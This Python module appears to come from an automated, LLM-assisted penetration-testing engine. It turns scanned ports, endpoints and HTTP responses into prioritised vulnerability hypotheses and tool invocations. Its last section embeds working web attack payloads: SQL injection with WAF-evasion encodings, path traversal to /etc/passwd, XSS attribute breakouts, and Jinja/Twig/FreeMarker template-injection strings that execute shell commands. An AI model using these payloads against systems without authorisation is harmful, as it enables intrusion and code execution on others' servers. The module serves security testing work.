import json
import logging
import re
from typing import Dict, List, Any, Optional
from pydantic import BaseModel, Field

logger = logging.getLogger("ai_asset_discovery.core.hypothesis_engine")


class SecurityHypothesis(BaseModel):
    id: str
    target: str  # host:port or URL
    vector_type: str  # "infrastructure_port", "web_parameter", "api_endpoint", "auth_form"
    parameter: Optional[str] = None
    method: str = "GET"
    vulnerability_class: str  # "RCE", "SQLi", "XSS", "LFI", "BOLA", "AuthBypass", "DefaultCreds", "InfoDisclosure"
    confidence: float = 0.85  # 0.0 to 1.0
    rationale: str
    recommended_tool: str  # "nuclei", "sqlmap", "dalfox", "bola_tester", "katana"
    tool_args: Dict[str, Any] = Field(default_factory=dict)
    status: str = "pending"  # "pending", "executing", "confirmed", "disproven", "skipped"
    research_references: List[Dict[str, str]] = Field(default_factory=list)
    bounty_prompt_key: Optional[str] = None


class HypothesisReasoningEngine:
    """
    Tactical Hypothesis & Reasoning Engine (Layer 2 of Autonomous Security Brain).
    Applies expert penetration tester OODA logic (Observe -> Orient -> Decide -> Act)
    to convert raw discovered assets and parameters into surgical, high-confidence attack hypotheses.
    Driven dynamically by Hybrid Graph RAG (PortSwigger/OWASP API/BChecks),
    BountyPrompt Engine, and Local LLMs.
    Zero static port dictionaries.
    """

    _hacktricks_rag_instance = None
    _hybrid_graph_rag_instance = None
    _bounty_prompt_instance = None

    @classmethod
    def _get_hacktricks_rag(cls):
        if cls._hacktricks_rag_instance is None:
            try:
                from core.hacktricks_rag import HackTricksVectorRAG
                cls._hacktricks_rag_instance = HackTricksVectorRAG()
            except Exception as e:
                logger.debug(f"[Hypothesis] HackTricksVectorRAG init note: {e}")
        return cls._hacktricks_rag_instance

    @classmethod
    def _get_hybrid_graph_rag(cls):
        if cls._hybrid_graph_rag_instance is None:
            try:
                from core.hybrid_graph_rag import hybrid_graph_rag
                cls._hybrid_graph_rag_instance = hybrid_graph_rag
            except Exception as e:
                logger.debug(f"[Hypothesis] HybridGraphRAG init note: {e}")
        return cls._hybrid_graph_rag_instance

    @classmethod
    def _get_bounty_prompt_engine(cls):
        if cls._bounty_prompt_instance is None:
            try:
                from core.bounty_prompt_engine import bounty_prompt_engine
                cls._bounty_prompt_instance = bounty_prompt_engine
            except Exception as e:
                logger.debug(f"[Hypothesis] BountyPromptEngine init note: {e}")
        return cls._bounty_prompt_instance

    # Dynamic parameter semantics mapped to real platform tools
    PARAM_RULES = [
        {
            "class": "SQLi",
            "tool": "sqlmap",
            "patterns": [r"^id$", r"id$", r"^user$", r"^uid$", r"^cat$", r"^item$", r"^num$", r"^order$", r"^account$", r"^artist$", r"^search_id$", r"^query$", r"^q$"],
            "rationale": "Parameter '{param}' acts as a database filter/key lookup. High probability of SQL Injection; test with SQLMap.",
            "tool_args": {"batch": True, "level": 2, "risk": 2},
        },
        {
            "class": "XSS",
            "tool": "dalfox",
            "patterns": [r"^name$", r"^q$", r"^query$", r"^search$", r"^msg$", r"^message$", r"^comment$", r"^txt$", r"^input$", r"^title$", r"^feedback$", r"^body$"],
            "rationale": "Parameter '{param}' accepts user text reflected in HTML DOM responses. High probability of XSS; test with Dalfox.",
            "tool_args": {"mining_dict": True},
        },
        {
            "class": "RCE",
            "tool": "direct_dast",
            "patterns": [r"^ip$", r"^cmd$", r"^command$", r"^exec$", r"^ping$", r"^host$", r"^target$", r"^addr$", r"^daemon$"],
            "rationale": "Parameter '{param}' passes system addresses or commands to OS shell functions. High probability of OS Command Injection.",
            "tool_args": {"tags": "rce,cmd-exec,dast"},
        },
        {
            "class": "LFI",
            "tool": "direct_dast",
            "patterns": [r"^page$", r"^file$", r"^include$", r"^doc$", r"^document$", r"^view$", r"^path$", r"^template$", r"^url$", r"^read$"],
            "rationale": "Parameter '{param}' references filesystem assets or templates. High probability of Local File Inclusion / Path Traversal.",
            "tool_args": {"tags": "lfi,traversal,dast"},
        },
        {
            "class": "BOLA",
            "tool": "bola_tester",
            "patterns": [r"^basket", r"^order", r"^user_id$", r"^account_id$", r"^profile_id$"],
            "rationale": "Parameter '{param}' references object identifiers in REST/API routes. High probability of Broken Object Level Authorization.",
            "tool_args": {"multi_user": True},
        },
    ]

    COMMON_WEB_PORTS = {80, 443, 8080, 8443, 8000, 8888, 3000, 5000, 8180, 9000, 9090}

    @classmethod
    def generate_infrastructure_hypotheses(
        cls,
        target_host: str,
        open_ports: List[int],
        service_banners: Optional[Dict[int, str]] = None,
    ) -> List[SecurityHypothesis]:
        """
        Orient: Analyzes open ports and banners dynamically using HackTricks Vector RAG
        across all 65,535 possible ports.
        """
        hypotheses = []
        banners = service_banners or {}
        ht_rag = cls._get_hacktricks_rag()

        for port in open_ports:
            banner = banners.get(port, "")
            h_id = f"hyp_infra_{port}"
            b_low = banner.lower()

            # 1. High-risk infrastructure service signatures
            if port == 445 or "samba" in b_low or "smb" in b_low:
                hypotheses.append(SecurityHypothesis(
                    id=f"{h_id}_rce",
                    target=f"{target_host}:{port}",
                    vector_type="infrastructure_port",
                    vulnerability_class="RCE",
                    confidence=0.92,
                    rationale=f"SMB/Samba detected on port {port}. Test for unauthenticated shares and remote code execution.",
                    recommended_tool="nuclei",
                    tool_args={"tags": "smb,samba"},
                ))
                continue
            elif port == 3632 or "distcc" in b_low:
                hypotheses.append(SecurityHypothesis(
                    id=f"{h_id}_rce",
                    target=f"{target_host}:{port}",
                    vector_type="infrastructure_port",
                    vulnerability_class="RCE",
                    confidence=0.95,
                    rationale=f"Distcc compilation daemon on port {port}. Highly prone to unauthenticated remote code execution (CVE-2004-2687).",
                    recommended_tool="nuclei",
                    tool_args={"tags": "distcc"},
                ))
                continue
            elif port == 5900 or "vnc" in b_low:
                hypotheses.append(SecurityHypothesis(
                    id=f"{h_id}_creds",
                    target=f"{target_host}:{port}",
                    vector_type="infrastructure_port",
                    vulnerability_class="DefaultCreds",
                    confidence=0.90,
                    rationale=f"VNC remote display open on port {port}. Highly prone to default or blank passwords.",
                    recommended_tool="nuclei",
                    tool_args={"tags": "vnc"},
                ))
                continue
            elif port == 21 or "ftp" in b_low:
                hypotheses.append(SecurityHypothesis(
                    id=f"{h_id}_auth",
                    target=f"{target_host}:{port}",
                    vector_type="infrastructure_port",
                    vulnerability_class="AuthBypass",
                    confidence=0.90,
                    rationale=f"FTP daemon listening on port {port}. Test for anonymous login and known daemon backdoors.",
                    recommended_tool="nuclei",
                    tool_args={"tags": "ftp"},
                ))
                continue

            # 2. Web / HTTP Services
            if port in cls.COMMON_WEB_PORTS or "http" in b_low or "apache" in b_low or "nginx" in b_low:
                hypotheses.append(SecurityHypothesis(
                    id=f"{h_id}_web",
                    target=f"{target_host}:{port}",
                    vector_type="infrastructure_port",
                    vulnerability_class="Misconfiguration",
                    confidence=0.85,
                    rationale=f"HTTP/Web service running on port {port}. Inspect with Katana crawler and Nuclei DAST templates.",
                    recommended_tool="nuclei",
                    tool_args={"tags": "cve,exposure,misconfig,dast"},
                ))
                continue

            # 3. Query HackTricks Vector RAG for any other port or banner
            query_term = f"port {port} {banner}".strip()
            rag_results = []
            if ht_rag:
                try:
                    rag_results = ht_rag.query_semantic(query_term, top_k=2)
                except Exception as e:
                    logger.debug(f"[Hypothesis] HackTricks query for port {port} note: {e}")

            if rag_results:
                top = rag_results[0]
                title = top.get("title") or f"Port {port}"
                section = top.get("section") or "Enumeration"
                combined_text = f"{title} {section}".lower()

                vclass = (
                    "RCE" if any(k in combined_text for k in ("rce", "remote code", "command", "exec", "shell"))
                    else "AuthBypass" if any(k in combined_text for k in ("auth", "login", "default", "cred", "anonymous"))
                    else "InfoDisclosure" if any(k in combined_text for k in ("info", "leak", "disclosure", "enum"))
                    else "Misconfiguration"
                )

                tag_candidate = re.sub(r"[^a-zA-Z0-9_-]", "", title.lower().split()[0])
                hypotheses.append(SecurityHypothesis(
                    id=f"{h_id}_{vclass.lower()}",
                    target=f"{target_host}:{port}",
                    vector_type="infrastructure_port",
                    vulnerability_class=vclass,
                    confidence=0.88,
                    rationale=f"Service on port {port} matches HackTricks offensive guide '{title}' ({section}). High risk of {vclass}.",
                    recommended_tool="nuclei",
                    tool_args={"tags": tag_candidate or f"port-{port}"},
                ))
            else:
                hypotheses.append(SecurityHypothesis(
                    id=f"{h_id}_generic",
                    target=f"{target_host}:{port}",
                    vector_type="infrastructure_port",
                    vulnerability_class="InfoDisclosure",
                    confidence=0.70,
                    rationale=f"Unknown service listening on port {port}. Test banner grabbing and protocol discovery.",
                    recommended_tool="nuclei",
                    tool_args={"tags": "network,discovery"},
                ))

        logger.info(f"[HYPOTHESIS] Generated {len(hypotheses)} dynamic infrastructure hypotheses for {target_host}")
        return hypotheses

    @classmethod
    def generate_web_hypotheses(
        cls,
        endpoints: List[Dict[str, Any]],
        detected_techs: Optional[List[str]] = None,
    ) -> List[SecurityHypothesis]:
        """
        Orient: Analyzes URL routes, forms, and parameter semantics to formulate surgical application hypotheses.
        """
        hypotheses = []
        seen_combos = set()
        techs = [t.lower() for t in (detected_techs or [])]

        for ep in endpoints:
            url = ep.get("url", "")
            method = ep.get("method", "GET").upper()
            params = ep.get("params", []) or ep.get("parameters", []) or []
            if isinstance(params, str):
                params = [params]

            url_lower = url.lower()

            # Path-based routing heuristics
            if "sqli" in url_lower or "sql_injection" in url_lower:
                if not params:
                    params = ["id"]
            elif "xss" in url_lower:
                if not params:
                    params = ["name"]
            elif "fi" in url_lower or "file_inclusion" in url_lower or "include" in url_lower:
                if not params:
                    params = ["page"]
            elif "exec" in url_lower or "command" in url_lower or "ping" in url_lower:
                if not params:
                    params = ["ip"]

            # REST / BOLA API path detection (e.g. /rest/basket/{id} or /api/orders/1)
            if any(k in url_lower for k in ("/rest/", "/api/", "/v1/", "/v2/")):
                if re.search(r"/[0-9]+", url_lower) or re.search(r"/\{[a-zA-Z0-9_\-]+\}", url_lower):
                    key = (url, "BOLA", None)
                    if key not in seen_combos:
                        seen_combos.add(key)
                        hypotheses.append(SecurityHypothesis(
                            id=f"hyp_web_{len(hypotheses)+1}_bola",
                            target=url,
                            vector_type="api_endpoint",
                            parameter="id",
                            method=method,
                            vulnerability_class="BOLA",
                            confidence=0.92,
                            rationale=f"API route '{url}' appears to bind object IDs in URL path without explicit tenant boundary. Test for BOLA/IDOR.",
                            recommended_tool="bola_tester",
                            tool_args={"target_url": url},
                        ))

            for param in params:
                p_name = param if isinstance(param, str) else param.get("name", "")
                if not p_name:
                    continue

                # 1. Dynamic Knowledge Graph & PortSwigger Research Retrieval
                hybrid_rag = cls._get_hybrid_graph_rag()
                bp_engine = cls._get_bounty_prompt_engine()
                dynamic_refs = []
                bounty_key = "vulnerable_parameters_issue" if bp_engine else None

                if hybrid_rag and hybrid_rag.is_indexed():
                    try:
                        g_info = hybrid_rag.get_attack_graph(tech=" ".join(techs), param=p_name)
                        for lab in g_info.get("relevant_portswigger_labs", []):
                            dynamic_refs.append({"title": lab["title"], "url": lab["url"], "type": "PortSwigger Lab"})
                        for bc in g_info.get("relevant_bchecks", []):
                            dynamic_refs.append({"title": bc["title"], "url": bc["url"], "type": "Burp BCheck"})
                    except Exception as e:
                        logger.debug(f"[Hypothesis] Graph lookup error for {p_name}: {e}")

                for rule in cls.PARAM_RULES:
                    vclass = rule["class"]
                    key = (url, vclass, p_name)
                    if key in seen_combos:
                        continue

                    matches = any(re.search(pat, p_name, re.IGNORECASE) for pat in rule["patterns"])
                    if matches:
                        seen_combos.add(key)
                        tool = rule["tool"]
                        t_args = dict(rule.get("tool_args", {}))

                        # If SQL database is in detected tech, bump confidence
                        confidence = 0.90 if vclass == "SQLi" and any("sql" in t for t in techs) else 0.85
                        rationale_text = rule["rationale"].format(param=p_name)
                        if dynamic_refs:
                            ref_titles = ", ".join([r["title"] for r in dynamic_refs[:2]])
                            rationale_text += f" [Grounding: {ref_titles}]"

                        hypotheses.append(SecurityHypothesis(
                            id=f"hyp_web_{len(hypotheses)+1}_{vclass.lower()}",
                            target=url,
                            vector_type="web_parameter",
                            parameter=p_name,
                            method=method,
                            vulnerability_class=vclass,
                            confidence=confidence,
                            rationale=rationale_text,
                            recommended_tool=tool,
                            tool_args=t_args,
                            research_references=dynamic_refs[:3],
                            bounty_prompt_key=bounty_key,
                        ))

        logger.info(f"[HYPOTHESIS] Generated {len(hypotheses)} dynamic web hypotheses.")
        return hypotheses

    @classmethod
    def chain_hypothesis(cls, finding: Dict[str, Any]) -> Optional[SecurityHypothesis]:
        """
        Synthesizes a chained attack hypothesis based on an established preliminary finding.
        """
        title = (finding.get("title") or finding.get("name") or "").lower()
        target = finding.get("target") or finding.get("matched_at") or ""
        param = finding.get("parameter") or ""

        if "lfi" in title or "file inclusion" in title or "traversal" in title:
            return SecurityHypothesis(
                id="hyp_chain_lfi_rce",
                target=target,
                vector_type="web_parameter",
                parameter=param,
                vulnerability_class="RCE",
                confidence=0.88,
                rationale="Confirmed Local File Inclusion allows pivoting to Remote Code Execution via log poisoning, session injection, or PHP wrappers.",
                recommended_tool="nuclei",
                tool_args={"tags": "rce,lfi-to-rce"},
            )
        elif "sqli" in title or "sql" in title:
            return SecurityHypothesis(
                id="hyp_chain_sqli_dump",
                target=target,
                vector_type="web_parameter",
                parameter=param,
                vulnerability_class="AuthBypass",
                confidence=0.90,
                rationale="Confirmed SQL Injection allows dumping user password hashes to achieve administrative authentication bypass.",
                recommended_tool="sqlmap",
                tool_args={"dump": True},
            )
        elif "bola" in title or "idor" in title:
            return SecurityHypothesis(
                id="hyp_chain_bola_ato",
                target=target,
                vector_type="api_endpoint",
                parameter=param,
                vulnerability_class="AuthBypass",
                confidence=0.92,
                rationale="Confirmed BOLA on object identifiers allows cross-tenant state manipulation leading to Account Takeover.",
                recommended_tool="bola_tester",
                tool_args={"ato": True},
            )
        return None


class BurpHypothesisEngine:
    """
    Phase 6: Invariant-Based Hypothesis Formulation Engine for Burp Agent.
    Transforms normalized baseline HTTP interactions into structured security invariant hypotheses
    backed by PortSwigger Academy methodologies and attack graph concepts.
    """

    @classmethod
    def formulate_hypotheses(
        cls,
        session: Any,
        kb_interface: Any,
        collaborator_generator: Optional[Any] = None,
        max_hypotheses: int = 3,
    ) -> List[Any]:
        """
        Derives prioritized hypotheses for an investigation session based on baseline request structure.
        """
        from core.investigation_state import Hypothesis, HypothesisStatus, InvestigationPhase

        if not session.baseline_request:
            logger.warning("[BurpHypothesisEngine] Session has no baseline request to formulate hypotheses.")
            return []

        req = session.baseline_request
        candidate_playbooks = []

        # 1. Parameter-driven playbook lookup
        param_tuples = req.get_all_parameter_names()
        for p_name, p_loc in param_tuples:
            p_val = ""
            if p_loc == "query" and p_name in req.query_params:
                p_val = req.query_params[p_name][0] if req.query_params[p_name] else ""
            elif p_loc == "form_body" and p_name in req.form_params:
                p_val = req.form_params[p_name][0] if req.form_params[p_name] else ""
            elif p_loc == "json_body" and isinstance(req.json_body, dict):
                p_val = req.json_body.get(p_name, "")
            elif p_loc == "cookie" and p_name in req.cookies:
                p_val = req.cookies.get(p_name, "")

            playbooks = kb_interface.get_playbooks_for_context(
                method=req.method,
                path=req.path,
                param_name=p_name,
                param_value=p_val,
                param_location=p_loc,
                content_type=req.content_type,
                is_authenticated=bool(req.auth_context or req.cookies or "authorization" in req.headers),
                headers=req.headers,
            )
            for pb in playbooks:
                candidate_playbooks.append((pb, p_name, p_loc, p_val))

        # 2. Path-driven parameter discovery (e.g. /api/accounts/1001)
        path_segments = req.path.split("?")[0].split("/")
        for idx, seg in enumerate(path_segments):
            if seg.isdigit() and len(seg) < 8:
                playbooks = kb_interface.get_playbooks_for_context(
                    method=req.method,
                    path=req.path,
                    param_name="id",
                    param_value=seg,
                    param_location="path",
                    content_type=req.content_type,
                    headers=req.headers,
                )
                for pb in playbooks:
                    candidate_playbooks.append((pb, "id", "path", seg))

        # 3. REST Collection route discovery (e.g. /api/users, /api/Users/, /rest/products)
        if not candidate_playbooks:
            clean_p = req.path.split("?")[0].rstrip("/")
            last_seg = clean_p.split("/")[-1].lower() if clean_p else ""
            if any(k in clean_p.lower() for k in ("/api/", "/rest/", "/v1/", "/v2/")) or last_seg in (
                "users", "user", "accounts", "account", "orders", "order", "items", "item", "products", "profile"
            ):
                # Probe child object resource (BOLA / Broken Object Level Authorization)
                playbooks = kb_interface.get_playbooks_for_context(
                    method=req.method,
                    path=f"{clean_p}/1",
                    param_name="id",
                    param_value="1",
                    param_location="path",
                    content_type=req.content_type,
                    headers=req.headers,
                )
                for pb in playbooks:
                    candidate_playbooks.append((pb, "id", "path", "1"))

                # Probe search / query filter parameter mining on collection
                search_playbooks = kb_interface.get_playbooks_for_context(
                    method=req.method,
                    path=clean_p,
                    param_name="q",
                    param_value="test",
                    param_location="query",
                    content_type=req.content_type,
                    headers=req.headers,
                )
                for pb in search_playbooks:
                    candidate_playbooks.append((pb, "q", "query", "test"))

        # 4. Deduplicate and score hypotheses
        seen_cats = set()
        formulated: List[Hypothesis] = []
        hyp_idx = 1

        for pb, p_name, p_loc, p_val in candidate_playbooks:
            key = (pb.category, p_name)
            if key in seen_cats:
                continue
            seen_cats.add(key)

            # Confidence weighting
            confidence = 0.80
            if pb.category == "BOLA" and (p_name in ("id", "account_id", "user_id") or str(p_val).isdigit()):
                confidence = 0.88
            elif pb.category == "SQLI" and p_loc in ("query", "form_body"):
                confidence = 0.82
            elif pb.category in ("FILE_INCLUSION", "PATH_TRAVERSAL"):
                confidence = 0.86
            elif pb.category == "MASS_ASSIGNMENT" and req.method in ("POST", "PUT") and "json" in req.content_type:
                confidence = 0.85
            elif pb.category == "SSRF" and p_name in ("url", "dest", "target", "callback", "redirect"):
                confidence = 0.85

            # OAST / Collaborator integration (SSRF, Cache Poisoning, and RFI in File Inclusion)
            collab_payload = None
            if pb.category in ("SSRF", "WEB_CACHE", "FILE_INCLUSION") and collaborator_generator:
                try:
                    collab_payload = collaborator_generator(custom_data=f"hyp_{hyp_idx}")
                except Exception as e:
                    logger.debug(f"[BurpHypothesisEngine] Collaborator generator notice: {e}")

            reasons = [
                f"Observed endpoint {req.method} {req.path}",
                f"Parameter '{p_name}' ({p_loc}) directly controls application data flow",
                f"PortSwigger methodology: {pb.technique}",
            ]

            hyp = Hypothesis(
                id=f"H{hyp_idx}",
                category=pb.category,
                target_param=p_name,
                param_location=p_loc,
                reason=reasons,
                confidence=confidence,
                security_invariant=pb.security_invariant,
                test_strategy=pb.testing_strategy,
                expected_secure=pb.expected_secure,
                expected_insecure=pb.expected_insecure,
                status=HypothesisStatus.PENDING,
                collaborator_payload=collab_payload,
            )
            formulated.append(hyp)
            hyp_idx += 1
            if len(formulated) >= max_hypotheses:
                break

        # Register with session
        for h in formulated:
            session.add_hypothesis(h)

        if formulated and session.phase in (InvestigationPhase.NEW, InvestigationPhase.OBSERVING, InvestigationPhase.UNDERSTANDING):
            session.transition_to(InvestigationPhase.HYPOTHESIS_CREATED, f"Formulated {len(formulated)} hypotheses")

        logger.info(f"[BurpHypothesisEngine] Generated {len(formulated)} hypotheses for {session.endpoint_id}")
        return formulated

    @classmethod
    def evaluate_response_clues_and_branch(
        cls,
        session: Any,
        hypothesis: Any,
        observation: Any,
    ) -> Optional[Any]:
        """
        Step 3: Adaptive Clue-Driven Hypothesis Formulation.
        Inspects runtime response clues (WAF blocks, stripping filters, reflection delimiters,
        and arithmetic evaluations) to dynamically formulate specialized derivative counter-hypotheses.
        """
        from core.investigation_state import Hypothesis, HypothesisStatus

        if not observation or not observation.response_received:
            return None

        resp = observation.response_received
        body = resp.body or ""
        body_low = body.lower()
        diff = observation.diff_summary or {}
        p_name = hypothesis.target_param
        p_loc = hypothesis.param_location
        orig_val = str(observation.original_val)
        mut_val = str(observation.mutated_val)

        existing_categories = set(h.category for h in session.hypotheses)

        # 1. WAF / Block Clue: HTTP 403 / 400 with WAF signature
        is_waf_block = (
            resp.status_code == 403
            or (resp.status_code == 400 and any(w in body_low for w in ("waf", "blocked", "firewall", "cloudflare", "attack detected", "forbidden", "access denied")))
            or diff.get("auth_barrier_hit")
        )
        if is_waf_block and "WAF_EVASION" not in existing_categories:
            logger.info(f"[BurpHypothesisEngine] CLUE DETECTED: WAF Block on {hypothesis.category}. Branching to WAF_EVASION.")
            waf_mutations = []
            if hypothesis.category == "SQLI":
                waf_mutations = [
                    {"label": "waf_comment_interleave", "value": f"{orig_val}'/*!50000OR*/1=1-- "},
                    {"label": "waf_url_double_encode", "value": f"{orig_val}%2527%20OR%201=1%20--%20"},
                ]
            elif hypothesis.category in ("FILE_INCLUSION", "PATH_TRAVERSAL"):
                waf_mutations = [
                    {"label": "waf_double_encode_path", "value": "%252e%252e%252f%252e%252e%252fetc%252fpasswd"},
                    {"label": "waf_null_byte_bypass", "value": "/etc/passwd%00"},
                ]
            elif hypothesis.category == "XSS":
                waf_mutations = [
                    {"label": "waf_img_onerror", "value": "<img src=x onerror=confirm(1)>"},
                    {"label": "waf_case_toggled_script", "value": "<sCrIpt>confirm(1)</sCrIpt>"},
                ]
            else:
                waf_mutations = [
                    {"label": "waf_param_pollution", "value": f"{mut_val}&{p_name}={mut_val}"},
                ]

            der_hyp = Hypothesis(
                id=f"H_DERIV_WAF_{len(session.hypotheses)+1}",
                category="WAF_EVASION",
                target_param=p_name,
                param_location=p_loc,
                reason=[
                    f"Prior {hypothesis.category} test triggered WAF block (HTTP {resp.status_code})",
                    "Adaptive pentest reasoning: test alternate encoding and token fragmentation bypasses",
                ],
                confidence=0.85,
                security_invariant="Application and WAF must block semantic attack payloads regardless of encoding variations",
                test_strategy="Execute URL double-encoding, SQL comment interleaving, and filter evasion variants",
                expected_secure=["403 Forbidden on all variants"],
                expected_insecure=["HTTP 200 with vulnerability execution proving WAF bypass"],
                status=HypothesisStatus.PENDING,
                custom_mutations=waf_mutations,
            )
            session.add_hypothesis(der_hyp)
            return der_hyp

        # 2. Stripping Filter Clue: Application stripped '../' leaving bare filename
        if hypothesis.category in ("PATH_TRAVERSAL", "FILE_INCLUSION") and "NESTED_TRAVERSAL" not in existing_categories:
            if ("../" in mut_val or "..\\" in mut_val) and (
                ("etc/passwd" in body and "/etc/passwd" not in body)
                or "no such file" in body_low
                or "failed to open stream" in body_low
            ):
                logger.info(f"[BurpHypothesisEngine] CLUE DETECTED: Path traversal stripping filter observed. Branching to NESTED_TRAVERSAL.")
                nested_mutations = [
                    {"label": "nested_slash_posix", "value": "....//....//....//....//etc/passwd"},
                    {"label": "nested_backslash_win", "value": "....\\\\....\\\\....\\\\windows\\\\win.ini"},
                    {"label": "url_encoded_dotdot", "value": "..%252f..%252f..%252fetc/passwd"},
                ]
                der_hyp = Hypothesis(
                    id=f"H_DERIV_NESTED_{len(session.hypotheses)+1}",
                    category="NESTED_TRAVERSAL",
                    target_param=p_name,
                    param_location=p_loc,
                    reason=[
                        "Observed potential non-recursive dot-dot-slash stripping filter in response",
                        "Adaptive pentest reasoning: test nested sequence '....//' which reverts to '../' after one pass",
                    ],
                    confidence=0.90,
                    security_invariant="Filesystem canonicalization must strictly constrain file resolution to storage root",
                    test_strategy="Inject recursive nested traversal sequences (....//) to bypass single-pass filters",
                    expected_secure=["404 Not Found", "Access Denied"],
                    expected_insecure=["POSIX /etc/passwd root account entry matched"],
                    status=HypothesisStatus.PENDING,
                    custom_mutations=nested_mutations,
                )
                session.add_hypothesis(der_hyp)
                return der_hyp

        # 3. HTML Attribute Reflection Clue: Canary reflected inside attribute quotes
        if hypothesis.category == "XSS" and "XSS_ATTRIBUTE_BREAKOUT" not in existing_categories:
            if "ai_sec_test" in body and "<xss_probe>" not in body:
                logger.info(f"[BurpHypothesisEngine] CLUE DETECTED: Reflection observed within HTML attribute. Branching to XSS_ATTRIBUTE_BREAKOUT.")
                attr_mutations = [
                    {"label": "attr_breakout_onfocus", "value": "\" onfocus=confirm(1) autofocus=\""},
                    {"label": "attr_breakout_onmouseover", "value": "' onmouseover=confirm(1) x='"},
                    {"label": "tag_breakout_close", "value": "\"><svg/onload=confirm(1)>"},
                ]
                der_hyp = Hypothesis(
                    id=f"H_DERIV_ATTR_{len(session.hypotheses)+1}",
                    category="XSS_ATTRIBUTE_BREAKOUT",
                    target_param=p_name,
                    param_location=p_loc,
                    reason=[
                        "Reflection detected in response but HTML tags were filtered or enclosed in quotes",
                        "Adaptive pentest reasoning: inject quote breakout and JavaScript event handler",
                    ],
                    confidence=0.88,
                    security_invariant="Untrusted input within HTML attributes must be context-escaped including quote delimiters",
                    test_strategy="Inject quote breakout delimiters and DOM event handlers (onfocus, onmouseover)",
                    expected_secure=["Quotes entity encoded (&quot; &#39;)", "Event handlers stripped"],
                    expected_insecure=["Unescaped quote with executable event handler reflected"],
                    status=HypothesisStatus.PENDING,
                    custom_mutations=attr_mutations,
                )
                session.add_hypothesis(der_hyp)
                return der_hyp

        # 4. SSTI Arithmetic Evaluated Clue: {{7*7}} evaluated to 49
        if (hypothesis.category == "SSTI" or "7*7" in mut_val) and "SSTI_RCE_ESCALATION" not in existing_categories:
            from core.invariant_verifier import InvariantVerifier
            base_b = session.baseline_response.body if session.baseline_response else ""
            ssti_proven, _ = InvariantVerifier.verify_ssti_arithmetic(mut_val, body, base_b)
            if ssti_proven:
                logger.info(f"[BurpHypothesisEngine] CLUE DETECTED: Template arithmetic evaluated. Branching to SSTI_RCE_ESCALATION.")
                rce_mutations = [
                    {"label": "jinja_os_popen", "value": "{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}"},
                    {"label": "twig_filter_system", "value": "{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}"},
                    {"label": "freemarker_exec", "value": "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}"},
                ]
                der_hyp = Hypothesis(
                    id=f"H_DERIV_SSTI_RCE_{len(session.hypotheses)+1}",
                    category="SSTI_RCE_ESCALATION",
                    target_param=p_name,
                    param_location=p_loc,
                    reason=[
                        "Arithmetic proof verified: template engine evaluated expression server-side",
                        "Adaptive pentest reasoning: escalate to template sandbox breakout and command execution",
                    ],
                    confidence=0.95,
                    security_invariant="Template engine must enforce strict sandbox boundaries and disallow code execution",
                    test_strategy="Inject engine-specific template sandbox breakouts to execute diagnostic command (id)",
                    expected_secure=["Sandbox execution error", "Command execution prevented"],
                    expected_insecure=["Output of 'uid=' reflected from server shell execution"],
                    status=HypothesisStatus.PENDING,
                    custom_mutations=rce_mutations,
                )
                session.add_hypothesis(der_hyp)
                return der_hyp

        return None

